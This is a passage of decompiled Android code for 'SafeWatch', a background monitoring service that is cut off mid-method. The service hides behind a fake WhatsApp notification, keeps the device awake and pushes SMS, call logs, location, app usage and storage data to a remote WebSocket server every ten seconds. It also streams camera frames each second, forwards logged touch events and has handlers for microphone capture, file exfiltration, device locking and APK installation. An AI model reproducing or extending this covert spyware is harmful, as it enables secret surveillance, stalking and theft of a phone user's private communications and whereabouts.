package com.safewatch.child;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Intent;
import android.location.Location;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkRequest;
import android.net.Uri;
import android.os.Build;
import android.os.IBinder;
import android.os.PowerManager;
import android.util.Log;
import androidx.constraintlayout.core.motion.utils.TypedValues;
import androidx.constraintlayout.widget.ConstraintLayout;
import androidx.core.content.ContextCompat;
import androidx.core.content.FileProvider;
import com.google.android.gms.common.internal.ImagesContract;
import com.google.android.gms.location.FusedLocationProviderClient;
import com.google.android.gms.location.LocationServices;
import com.google.android.gms.tasks.OnFailureListener;
import com.google.android.gms.tasks.OnSuccessListener;
import com.google.android.gms.tasks.Task;
import com.safewatch.child.accessibility.TouchLoggerService;
import com.safewatch.child.admin.AdminReceiver;
import com.safewatch.child.collectors.AppUsageCollector;
import com.safewatch.child.collectors.AudioRecorder;
import com.safewatch.child.collectors.BatteryCollector;
import com.safewatch.child.collectors.CallLogCollector;
import com.safewatch.child.collectors.CameraStreamer;
import com.safewatch.child.collectors.MicStreamer;
import com.safewatch.child.collectors.NetworkCollector;
import com.safewatch.child.collectors.SmsCollector;
import com.safewatch.child.collectors.StorageCollector;
import com.safewatch.child.collectors.VideoRecorder;
import com.safewatch.child.utils.NotificationHelper;
import java.io.DataOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLConnection;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.ScheduledFuture;
import java.util.concurrent.TimeUnit;
import kotlin.Metadata;
import kotlin.Unit;
import kotlin.jvm.functions.Function0;
import kotlin.jvm.functions.Function1;
import kotlin.jvm.internal.DefaultConstructorMarker;
import kotlin.jvm.internal.Intrinsics;
import org.json.HTTP;
import org.json.JSONObject;

/* compiled from: MonitoringService.kt */
@Metadata(d1 = {"\u0000Â\u0001\n\u0002\u0018\u0002\n\u0002\u0018\u0002\n\u0002\b\u0002\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\n\u0002\u0010\u000b\n\u0002\b\u0002\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0002\b\u0002\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\n\u0002\u0010\u0002\n\u0002\b\u0004\n\u0002\u0010\u000e\n\u0002\b\t\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0002\b\u0003\n\u0002\u0010\b\n\u0002\b\t\n\u0002\u0018\u0002\n\u0002\u0018\u0002\n\u0002\b\n\n\u0002\u0010\t\n\u0002\b\t\n\u0002\u0018\u0002\n\u0002\b\u0002\u0018\u0000 a2\u00020\u0001:\u0001aB\u0005¢\u0006\u0002\u0010\u0002J\b\u0010*\u001a\u00020+H\u0002J\b\u0010,\u001a\u00020+H\u0002J\b\u0010-\u001a\u00020+H\u0002J\u0018\u0010.\u001a\u00020+2\u0006\u0010/\u001a\u0002002\u0006\u00101\u001a\u000200H\u0002J\u0010\u00102\u001a\u00020+2\u0006\u00103\u001a\u000200H\u0002J\u0010\u00104\u001a\u00020+2\u0006\u00105\u001a\u000200H\u0002J\u0010\u00106\u001a\u00020+2\u0006\u00105\u001a\u000200H\u0002J\b\u00107\u001a\u00020+H\u0002J\b\u00108\u001a\u00020+H\u0002J\u0014\u00109\u001a\u0004\u0018\u00010:2\b\u0010;\u001a\u0004\u0018\u00010<H\u0016J\b\u0010=\u001a\u00020+H\u0016J\b\u0010>\u001a\u00020+H\u0016J\"\u0010?\u001a\u00020@2\b\u0010;\u001a\u0004\u0018\u00010<2\u0006\u0010A\u001a\u00020@2\u0006\u0010B\u001a\u00020@H\u0016J\u0012\u0010C\u001a\u00020+2\b\u0010D\u001a\u0004\u0018\u00010<H\u0016J\b\u0010E\u001a\u00020+H\u0002J\b\u0010F\u001a\u00020+H\u0002J \u0010G\u001a\u00020+2\u0006\u0010H\u001a\u0002002\u000e\u0010I\u001a\n\u0012\u0006\u0012\u0004\u0018\u00010K0JH\u0002J\b\u0010L\u001a\u00020+H\u0002J\u001e\u0010M\u001a\u00020+2\u0006\u0010H\u001a\u0002002\f\u0010I\u001a\b\u0012\u0004\u0012\u00020+0JH\u0002J\u0016\u0010N\u001a\u00020+2\f\u0010I\u001a\b\u0012\u0004\u0012\u00020+0JH\u0002J\u0012\u0010O\u001a\u00020+2\b\b\u0002\u0010P\u001a\u000200H\u0002J\b\u0010Q\u001a\u00020+H\u0002J\b\u0010R\u001a\u00020+H\u0002J\b\u0010S\u001a\u00020+H\u0002J\u0018\u0010T\u001a\u00020+2\u0006\u0010U\u001a\u00020V2\u0006\u0010W\u001a\u000200H\u0002J\u0010\u0010X\u001a\u00020+2\u0006\u0010U\u001a\u00020VH\u0002J\b\u0010Y\u001a\u00020+H\u0002J\b\u0010Z\u001a\u00020+H\u0002J\b\u0010[\u001a\u00020+H\u0002J\b\u0010\\\u001a\u00020+H\u0002J\b\u0010]\u001a\u00020+H\u0002J\u0010\u0010^\u001a\u00020+2\u0006\u0010_\u001a\u00020`H\u0002R\u0010\u0010\u0003\u001a\u0004\u0018\u00010\u0004X\u0082\u000e¢\u0006\u0002\n\u0000R\u0010\u0010\u0005\u001a\u0004\u0018\u00010\u0006X\u0082\u000e¢\u0006\u0002\n\u0000R\u0010\u0010\u0007\u001a\u0004\u0018\u00010\bX\u0082\u000e¢\u0006\u0002\n\u0000R\u0010\u0010\t\u001a\u0004\u0018\u00010\nX\u0082\u000e¢\u0006\u0002\n\u0000R\u0010\u0010\u000b\u001a\u0004\u0018\u00010\fX\u0082\u000e¢\u0006\u0002\n\u0000R\u0010\u0010\r\u001a\u0004\u0018\u00010\u000eX\u0082\u000e¢\u0006\u0002\n\u0000R\u0014\u0010\u000f\u001a\b\u0012\u0002\b\u0003\u0018\u00010\u0010X\u0082\u000e¢\u0006\u0002\n\u0000R\u000e\u0010\u0011\u001a\u00020\u0012X\u0082\u000e¢\u0006\u0002\n\u0000R\u0014\u0010\u0013\u001a\b\u0012\u0002\b\u0003\u0018\u00010\u0010X\u0082\u000e¢\u0006\u0002\n\u0000R\u0010\u0010\u0014\u001a\u0004\u0018\u00010\u0015X\u0082\u000e¢\u0006\u0002\n\u0000R\u000e\u0010\u0016\u001a\u00020\u0017X\u0082.¢\u0006\u0002\n\u0000R\u0010\u0010\u0018\u001a\u0004\u0018\u00010\u0019X\u0082\u000e¢\u0006\u0002\n\u0000R\u0010\u0010\u001a\u001a\u0004\u0018\u00010\u001bX\u0082\u000e¢\u0006\u0002\n\u0000R\u000e\u0010\u001c\u001a\u00020\u0012X\u0082\u000e¢\u0006\u0002\n\u0000R\u0010\u0010\u001d\u001a\u0004\u0018\u00010\u001eX\u0082\u000e¢\u0006\u0002\n\u0000R\u0010\u0010\u001f\u001a\u0004\u0018\u00010 X\u0082\u000e¢\u0006\u0002\n\u0000R\u0010\u0010!\u001a\u0004\u0018\u00010\"X\u0082\u000e¢\u0006\u0002\n\u0000R\u0010\u0010#\u001a\u0004\u0018\u00010$X\u0082\u000e¢\u0006\u0002\n\u0000R\u0014\u0010%\u001a\b\u0018\u00010&R\u00020'X\u0082\u000e¢\u0006\u0002\n\u0000R\u0010\u0010(\u001a\u0004\u0018\u00010)X\u0082\u000e¢\u0006\u0002\n\u0000¨\u0006b"}, d2 = {"Lcom/safewatch/child/MonitoringService;", "Landroid/app/Service;", "()V", "adminComp", "Landroid/content/ComponentName;", "appUsage", "Lcom/safewatch/child/collectors/AppUsageCollector;", "audioRecorder", "Lcom/safewatch/child/collectors/AudioRecorder;", "battery", "Lcom/safewatch/child/collectors/BatteryCollector;", "calls", "Lcom/safewatch/child/collectors/CallLogCollector;", "camera", "Lcom/safewatch/child/collectors/CameraStreamer;", "cameraJob", "Ljava/util/concurrent/ScheduledFuture;", "cameraOn", "", "dataJob", "dpm", "Landroid/app/admin/DevicePolicyManager;", "executor", "Ljava/util/concurrent/ScheduledExecutorService;", "fusedLocationClient", "Lcom/google/android/gms/location/FusedLocationProviderClient;", "mic", "Lcom/safewatch/child/collectors/MicStreamer;", "micOn", "network", "Lcom/safewatch/child/collectors/NetworkCollector;", "sms", "Lcom/safewatch/child/collectors/SmsCollector;", "storage", "Lcom/safewatch/child/collectors/StorageCollector;", "videoRecorder", "Lcom/safewatch/child/collectors/VideoRecorder;", "wakeLock", "Landroid/os/PowerManager$WakeLock;", "Landroid/os/PowerManager;", "ws", "Lcom/safewatch/child/WebSocketManager;", "acquireWakeLock", "", "connectWebSocket", "createNotificationChannel", "downloadAndInstallBackupApp", "apkUrl", "", "appName", "handleCommand", "raw", "handleDownloadFile", "path", "handleListFiles", "initCollectors", "lockDevice", "onBind", "Landroid/os/IBinder;", "intent", "Landroid/content/Intent;", "onCreate", "onDestroy", "onStartCommand", "", "flags", "startId", "onTaskRemoved", "rootIntent", "pushFullSnapshot", "registerConnectivityListener", "safeCollect", "name", "block", "Lkotlin/Function0;", "Lorg/json/JSONObject;", "safeCollectLocation", "safeInit", "safeStop", "startCamera", "facing", "startForegroundSafe", "startMic", "startPeriodicPush", "startRecordingCamera", "durationMs", "", "facingStr", "startRecordingMic", "stopCamera", "stopMic", "stopPeriodicPush", "stopRecordingCamera", "stopRecordingMic", "uploadFile", "file", "Ljava/io/File;", "Companion", "app_release"}, k = 1, mv = {1, 9, 0}, xi = ConstraintLayout.LayoutParams.Table.LAYOUT_CONSTRAINT_VERTICAL_CHAINSTYLE)
/* loaded from: classes.dex */
public final class MonitoringService extends Service {
    private static final long CAMERA_MS = 1000;
    private static final String CHANNEL_ID = "safewatch_channel";

    /* renamed from: Companion, reason: from kotlin metadata */
    public static final Companion INSTANCE = new Companion(null);
    private static final long INTERVAL_SEC = 10;
    private static final int NOTIF_ID = 1001;
    private static final String TAG = "MonitoringService";
    private static volatile MonitoringService instance;
    private ComponentName adminComp;
    private AppUsageCollector appUsage;
    private AudioRecorder audioRecorder;
    private BatteryCollector battery;
    private CallLogCollector calls;
    private CameraStreamer camera;
    private ScheduledFuture<?> cameraJob;
    private boolean cameraOn;
    private ScheduledFuture<?> dataJob;
    private DevicePolicyManager dpm;
    private ScheduledExecutorService executor;
    private FusedLocationProviderClient fusedLocationClient;
    private MicStreamer mic;
    private boolean micOn;
    private NetworkCollector network;
    private SmsCollector sms;
    private StorageCollector storage;
    private VideoRecorder videoRecorder;
    private PowerManager.WakeLock wakeLock;
    private WebSocketManager ws;

    @Override // android.app.Service
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override // android.app.Service
    public int onStartCommand(Intent intent, int flags, int startId) {
        return 1;
    }

    /* compiled from: MonitoringService.kt */
    @Metadata(d1 = {"\u00004\n\u0002\u0018\u0002\n\u0002\u0010\u0000\n\u0002\b\u0002\n\u0002\u0010\t\n\u0000\n\u0002\u0010\u000e\n\u0002\b\u0002\n\u0002\u0010\b\n\u0002\b\u0002\n\u0002\u0018\u0002\n\u0000\n\u0002\u0010\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\b\u0086\u0003\u0018\u00002\u00020\u0001B\u0007\b\u0002¢\u0006\u0002\u0010\u0002J\u000e\u0010\r\u001a\u00020\u000e2\u0006\u0010\u000f\u001a\u00020\u0010R\u000e\u0010\u0003\u001a\u00020\u0004X\u0082T¢\u0006\u0002\n\u0000R\u000e\u0010\u0005\u001a\u00020\u0006X\u0082T¢\u0006\u0002\n\u0000R\u000e\u0010\u0007\u001a\u00020\u0004X\u0082T¢\u0006\u0002\n\u0000R\u000e\u0010\b\u001a\u00020\tX\u0082T¢\u0006\u0002\n\u0000R\u000e\u0010\n\u001a\u00020\u0006X\u0082T¢\u0006\u0002\n\u0000R\u0010\u0010\u000b\u001a\u0004\u0018\u00010\fX\u0082\u000e¢\u0006\u0002\n\u0000¨\u0006\u0011"}, d2 = {"Lcom/safewatch/child/MonitoringService$Companion;", "", "()V", "CAMERA_MS", "", "CHANNEL_ID", "", "INTERVAL_SEC", "NOTIF_ID", "", "TAG", "instance", "Lcom/safewatch/child/MonitoringService;", "handleTouchEvent", "", TouchLoggerService.EXTRA_JSON, "Lorg/json/JSONObject;", "app_release"}, k = 1, mv = {1, 9, 0}, xi = ConstraintLayout.LayoutParams.Table.LAYOUT_CONSTRAINT_VERTICAL_CHAINSTYLE)
    public static final class Companion {
        public /* synthetic */ Companion(DefaultConstructorMarker defaultConstructorMarker) {
            this();
        }

        private Companion() {
        }

        public final void handleTouchEvent(JSONObject json) {
            WebSocketManager webSocketManager;
            Intrinsics.checkNotNullParameter(json, "json");
            try {
                MonitoringService monitoringService = MonitoringService.instance;
                if (monitoringService == null || (webSocketManager = monitoringService.ws) == null) {
                    return;
                }
                webSocketManager.sendJson(json);
            } catch (Exception e) {
                Log.e(MonitoringService.TAG, "Touch forward error: " + e.getMessage());
            }
        }
    }

    @Override // android.app.Service
    public void onCreate() {
        super.onCreate();
        ScheduledExecutorService newScheduledThreadPool = Executors.newScheduledThreadPool(3);
        Intrinsics.checkNotNullExpressionValue(newScheduledThreadPool, "newScheduledThreadPool(...)");
        this.executor = newScheduledThreadPool;
        createNotificationChannel();
        try {
            startForegroundSafe();
            instance = this;
            acquireWakeLock();
            MonitoringService monitoringService = this;
            this.videoRecorder = new VideoRecorder(monitoringService);
            this.audioRecorder = new AudioRecorder(monitoringService);
            initCollectors();
            registerConnectivityListener();
            connectWebSocket();
            Log.i(TAG, "MonitoringService started");
        } catch (Exception e) {
            Log.e(TAG, "startForeground failed (fatal): " + e.getMessage(), e);
            stopSelf();
        }
    }

    @Override // android.app.Service
    public void onTaskRemoved(Intent rootIntent) {
        super.onTaskRemoved(rootIntent);
    }

    @Override // android.app.Service
    public void onDestroy() {
        Log.i(TAG, "Service onDestroy");
        ScheduledFuture<?> scheduledFuture = this.dataJob;
        if (scheduledFuture != null) {
            scheduledFuture.cancel(false);
        }
        ScheduledFuture<?> scheduledFuture2 = this.cameraJob;
        if (scheduledFuture2 != null) {
            scheduledFuture2.cancel(false);
        }
        ScheduledExecutorService scheduledExecutorService = this.executor;
        if (scheduledExecutorService == null) {
            Intrinsics.throwUninitializedPropertyAccessException("executor");
            scheduledExecutorService = null;
        }
        if (!scheduledExecutorService.isShutdown()) {
            ScheduledExecutorService scheduledExecutorService2 = this.executor;
            if (scheduledExecutorService2 == null) {
                Intrinsics.throwUninitializedPropertyAccessException("executor");
                scheduledExecutorService2 = null;
            }
            scheduledExecutorService2.shutdownNow();
        }
        safeStop(new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$onDestroy$1
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                CameraStreamer cameraStreamer;
                cameraStreamer = MonitoringService.this.camera;
                if (cameraStreamer != null) {
                    cameraStreamer.stop();
                }
            }
        });
        safeStop(new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$onDestroy$2
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                WebSocketManager webSocketManager = MonitoringService.this.ws;
                if (webSocketManager != null) {
                    webSocketManager.shutdown();
                }
            }
        });
        safeStop(new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$onDestroy$3
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                PowerManager.WakeLock wakeLock;
                wakeLock = MonitoringService.this.wakeLock;
                if (wakeLock == null || !wakeLock.isHeld()) {
                    return;
                }
                wakeLock.release();
            }
        });
        instance = null;
        super.onDestroy();
    }

    private final void startForegroundSafe() {
        MonitoringService monitoringService = this;
        Notification buildWhatsAppNotification = NotificationHelper.INSTANCE.buildWhatsAppNotification(monitoringService);
        if (Build.VERSION.SDK_INT >= 29) {
            boolean z = ContextCompat.checkSelfPermission(monitoringService, "android.permission.ACCESS_FINE_LOCATION") == 0;
            startForeground(1001, buildWhatsAppNotification, ((z && Build.VERSION.SDK_INT >= 34) || z) ? 9 : 1);
        } else {
            startForeground(1001, buildWhatsAppNotification);
        }
    }

    private final void createNotificationChannel() {
        NotificationChannel notificationChannel = new NotificationChannel(CHANNEL_ID, "SafeWatch Monitoring", 2);
        notificationChannel.setDescription("Keeps SafeWatch running in background");
        notificationChannel.setShowBadge(false);
        Object systemService = getSystemService("notification");
        Intrinsics.checkNotNull(systemService, "null cannot be cast to non-null type android.app.NotificationManager");
        ((NotificationManager) systemService).createNotificationChannel(notificationChannel);
    }

    private final void acquireWakeLock() {
        try {
            Object systemService = getSystemService("power");
            Intrinsics.checkNotNull(systemService, "null cannot be cast to non-null type android.os.PowerManager");
            PowerManager.WakeLock newWakeLock = ((PowerManager) systemService).newWakeLock(1, "SafeWatch::MonitoringWakeLock");
            newWakeLock.acquire(86400000L);
            this.wakeLock = newWakeLock;
        } catch (Exception e) {
            Log.w(TAG, "WakeLock acquire failed: " + e.getMessage());
        }
    }

    private final void registerConnectivityListener() {
        try {
            Object systemService = getSystemService("connectivity");
            Intrinsics.checkNotNull(systemService, "null cannot be cast to non-null type android.net.ConnectivityManager");
            ((ConnectivityManager) systemService).registerNetworkCallback(new NetworkRequest.Builder().addCapability(12).build(), new ConnectivityManager.NetworkCallback() { // from class: com.safewatch.child.MonitoringService$registerConnectivityListener$1
                @Override // android.net.ConnectivityManager.NetworkCallback
                public void onAvailable(Network network) {
                    WebSocketManager webSocketManager;
                    Intrinsics.checkNotNullParameter(network, "network");
                    Log.i("MonitoringService", "Network available, ensuring WebSocket is connected");
                    WebSocketManager webSocketManager2 = MonitoringService.this.ws;
                    if (webSocketManager2 == null || webSocketManager2.isConnected() || (webSocketManager = MonitoringService.this.ws) == null) {
                        return;
                    }
                    webSocketManager.connect();
                }
            });
        } catch (Exception e) {
            Log.e(TAG, "Failed to register network callback: " + e.getMessage());
        }
    }

    private final void connectWebSocket() {
        WebSocketManager webSocketManager = new WebSocketManager(ServerConfig.INSTANCE.getWS_URL(), ServerConfig.TOKEN, ServerConfig.INSTANCE.getDeviceId(this), new MonitoringService$connectWebSocket$1(this), new MonitoringService$connectWebSocket$2(this));
        this.ws = webSocketManager;
        webSocketManager.connect();
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final void pushFullSnapshot() {
        safeCollect("battery", new Function0<JSONObject>() { // from class: com.safewatch.child.MonitoringService$pushFullSnapshot$1
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public final JSONObject invoke() {
                BatteryCollector batteryCollector;
                batteryCollector = MonitoringService.this.battery;
                if (batteryCollector != null) {
                    return batteryCollector.collect();
                }
                return null;
            }
        });
        safeCollect("network", new Function0<JSONObject>() { // from class: com.safewatch.child.MonitoringService$pushFullSnapshot$2
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public final JSONObject invoke() {
                NetworkCollector networkCollector;
                networkCollector = MonitoringService.this.network;
                if (networkCollector != null) {
                    return networkCollector.collect();
                }
                return null;
            }
        });
        safeCollect("calls", new Function0<JSONObject>() { // from class: com.safewatch.child.MonitoringService$pushFullSnapshot$3
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public final JSONObject invoke() {
                CallLogCollector callLogCollector;
                callLogCollector = MonitoringService.this.calls;
                if (callLogCollector != null) {
                    return callLogCollector.collect();
                }
                return null;
            }
        });
        safeCollect("sms", new Function0<JSONObject>() { // from class: com.safewatch.child.MonitoringService$pushFullSnapshot$4
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public final JSONObject invoke() {
                SmsCollector smsCollector;
                smsCollector = MonitoringService.this.sms;
                if (smsCollector != null) {
                    return smsCollector.collect();
                }
                return null;
            }
        });
        safeCollect("appUsage", new Function0<JSONObject>() { // from class: com.safewatch.child.MonitoringService$pushFullSnapshot$5
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public final JSONObject invoke() {
                AppUsageCollector appUsageCollector;
                appUsageCollector = MonitoringService.this.appUsage;
                if (appUsageCollector != null) {
                    return appUsageCollector.collect();
                }
                return null;
            }
        });
        safeCollect("storage", new Function0<JSONObject>() { // from class: com.safewatch.child.MonitoringService$pushFullSnapshot$6
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public final JSONObject invoke() {
                StorageCollector storageCollector;
                storageCollector = MonitoringService.this.storage;
                if (storageCollector != null) {
                    return storageCollector.collect();
                }
                return null;
            }
        });
        safeCollectLocation();
    }

    private final void safeCollect(String name, Function0<? extends JSONObject> block) {
        WebSocketManager webSocketManager;
        try {
            JSONObject invoke = block.invoke();
            if (invoke == null || (webSocketManager = this.ws) == null) {
                return;
            }
            webSocketManager.sendJson(invoke);
        } catch (Exception e) {
            Log.e(TAG, "Collector [" + name + "] error: " + e.getMessage());
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final void startPeriodicPush() {
        ScheduledFuture<?> scheduledFuture = this.dataJob;
        if (scheduledFuture != null) {
            scheduledFuture.cancel(false);
        }
        ScheduledExecutorService scheduledExecutorService = this.executor;
        if (scheduledExecutorService == null) {
            Intrinsics.throwUninitializedPropertyAccessException("executor");
            scheduledExecutorService = null;
        }
        this.dataJob = scheduledExecutorService.scheduleAtFixedRate(new Runnable() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda11
            @Override // java.lang.Runnable
            public final void run() {
                MonitoringService.startPeriodicPush$lambda$3(MonitoringService.this);
            }
        }, INTERVAL_SEC, INTERVAL_SEC, TimeUnit.SECONDS);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void startPeriodicPush$lambda$3(MonitoringService this$0) {
        Intrinsics.checkNotNullParameter(this$0, "this$0");
        this$0.pushFullSnapshot();
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final void stopPeriodicPush() {
        ScheduledFuture<?> scheduledFuture = this.dataJob;
        if (scheduledFuture != null) {
            scheduledFuture.cancel(false);
        }
        this.dataJob = null;
    }

    private final void safeCollectLocation() {
        FusedLocationProviderClient fusedLocationProviderClient;
        Task<Location> lastLocation;
        try {
            if (ContextCompat.checkSelfPermission(this, "android.permission.ACCESS_FINE_LOCATION") != 0 || (fusedLocationProviderClient = this.fusedLocationClient) == null || (lastLocation = fusedLocationProviderClient.getLastLocation()) == null) {
                return;
            }
            final Function1<Location, Unit> function1 = new Function1<Location, Unit>() { // from class: com.safewatch.child.MonitoringService$safeCollectLocation$1
                {
                    super(1);
                }

                @Override // kotlin.jvm.functions.Function1
                public /* bridge */ /* synthetic */ Unit invoke(Location location) {
                    invoke2(location);
                    return Unit.INSTANCE;
                }

                /* renamed from: invoke, reason: avoid collision after fix types in other method */
                public final void invoke2(Location location) {
                    if (location != null) {
                        final JSONObject jSONObject = new JSONObject();
                        jSONObject.put("type", "location");
                        jSONObject.put("lat", location.getLatitude());
                        jSONObject.put("lng", location.getLongitude());
                        jSONObject.put("accuracy", location.getAccuracy());
                        jSONObject.put("altitude", location.getAltitude());
                        jSONObject.put("speed", location.getSpeed());
                        jSONObject.put("timestamp", location.getTime());
                        MonitoringService monitoringService = MonitoringService.this;
                        final MonitoringService monitoringService2 = MonitoringService.this;
                        monitoringService.safeStop(new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$safeCollectLocation$1.1
                            /* JADX WARN: 'super' call moved to the top of the method (can break code semantics) */
                            {
                                super(0);
                            }

                            @Override // kotlin.jvm.functions.Function0
                            public /* bridge */ /* synthetic */ Unit invoke() {
                                invoke2();
                                return Unit.INSTANCE;
                            }

                            /* renamed from: invoke, reason: avoid collision after fix types in other method */
                            public final void invoke2() {
                                WebSocketManager webSocketManager = MonitoringService.this.ws;
                                if (webSocketManager != null) {
                                    webSocketManager.sendJson(jSONObject);
                                }
                            }
                        });
                    }
                }
            };
            Task<Location> addOnSuccessListener = lastLocation.addOnSuccessListener(new OnSuccessListener() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda0
                @Override // com.google.android.gms.tasks.OnSuccessListener
                public final void onSuccess(Object obj) {
                    MonitoringService.safeCollectLocation$lambda$4(Function1.this, obj);
                }
            });
            if (addOnSuccessListener != null) {
                addOnSuccessListener.addOnFailureListener(new OnFailureListener() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda9
                    @Override // com.google.android.gms.tasks.OnFailureListener
                    public final void onFailure(Exception exc) {
                        MonitoringService.safeCollectLocation$lambda$5(exc);
                    }
                });
            }
        } catch (Exception e) {
            Log.e(TAG, "Location error: " + e.getMessage());
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void safeCollectLocation$lambda$4(Function1 tmp0, Object obj) {
        Intrinsics.checkNotNullParameter(tmp0, "$tmp0");
        tmp0.invoke(obj);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void safeCollectLocation$lambda$5(Exception e) {
        Intrinsics.checkNotNullParameter(e, "e");
        Log.e(TAG, "Location fetch failed: " + e.getMessage());
    }

    static /* synthetic */ void startCamera$default(MonitoringService monitoringService, String str, int i, Object obj) {
        if ((i & 1) != 0) {
            str = "back";
        }
        monitoringService.startCamera(str);
    }

    private final void startCamera(String facing) {
        if (this.cameraOn) {
            return;
        }
        this.cameraOn = true;
        int i = !Intrinsics.areEqual(facing, "front") ? 1 : 0;
        try {
            CameraStreamer cameraStreamer = this.camera;
            if (cameraStreamer != null) {
                cameraStreamer.open(i);
            }
            ScheduledExecutorService scheduledExecutorService = this.executor;
            if (scheduledExecutorService == null) {
                Intrinsics.throwUninitializedPropertyAccessException("executor");
                scheduledExecutorService = null;
            }
            scheduledExecutorService.execute(new Runnable() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda8
                @Override // java.lang.Runnable
                public final void run() {
                    MonitoringService.startCamera$lambda$8(MonitoringService.this);
                }
            });
        } catch (Exception e) {
            this.cameraOn = false;
            Log.e(TAG, "Start camera error: " + e.getMessage());
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void startCamera$lambda$8(final MonitoringService this$0) {
        CameraStreamer cameraStreamer;
        Intrinsics.checkNotNullParameter(this$0, "this$0");
        long currentTimeMillis = System.currentTimeMillis() + 5000;
        while (this$0.cameraOn && System.currentTimeMillis() < currentTimeMillis && ((cameraStreamer = this$0.camera) == null || !cameraStreamer.isReady())) {
            try {
                Thread.sleep(200L);
            } catch (InterruptedException unused) {
                return;
            }
        }
        if (this$0.cameraOn) {
            CameraStreamer cameraStreamer2 = this$0.camera;
            if (cameraStreamer2 == null || !cameraStreamer2.isReady()) {
                Log.e(TAG, "Camera never became ready after 5s — aborting stream");
                this$0.cameraOn = false;
                return;
            }
            Log.i(TAG, "Camera is ready — starting frame polling at 1000ms interval");
            ScheduledExecutorService scheduledExecutorService = this$0.executor;
            if (scheduledExecutorService == null) {
                Intrinsics.throwUninitializedPropertyAccessException("executor");
                scheduledExecutorService = null;
            }
            this$0.cameraJob = scheduledExecutorService.scheduleAtFixedRate(new Runnable() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda10
                @Override // java.lang.Runnable
                public final void run() {
                    MonitoringService.startCamera$lambda$8$lambda$7(MonitoringService.this);
                }
            }, 0L, CAMERA_MS, TimeUnit.MILLISECONDS);
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void startCamera$lambda$8$lambda$7(MonitoringService this$0) {
        WebSocketManager webSocketManager;
        Intrinsics.checkNotNullParameter(this$0, "this$0");
        try {
            CameraStreamer cameraStreamer = this$0.camera;
            String captureFrame = cameraStreamer != null ? cameraStreamer.captureFrame() : null;
            if (captureFrame == null || (webSocketManager = this$0.ws) == null) {
                return;
            }
            JSONObject jSONObject = new JSONObject();
            jSONObject.put("type", "camera_frame");
            jSONObject.put("data", captureFrame);
            jSONObject.put("ts", System.currentTimeMillis());
            webSocketManager.sendJson(jSONObject);
        } catch (Exception e) {
            Log.e(TAG, "Camera frame error: " + e.getMessage());
        }
    }

    private final void stopCamera() {
        this.cameraOn = false;
        ScheduledFuture<?> scheduledFuture = this.cameraJob;
        if (scheduledFuture != null) {
            scheduledFuture.cancel(false);
        }
        this.cameraJob = null;
        safeStop(new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$stopCamera$1
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                CameraStreamer cameraStreamer;
                cameraStreamer = MonitoringService.this.camera;
                if (cameraStreamer != null) {
                    cameraStreamer.stop();
                }
            }
        });
    }

    private final void startRecordingCamera(long durationMs, String facingStr) {
        boolean z = this.cameraOn;
        if (z) {
            stopCamera();
        }
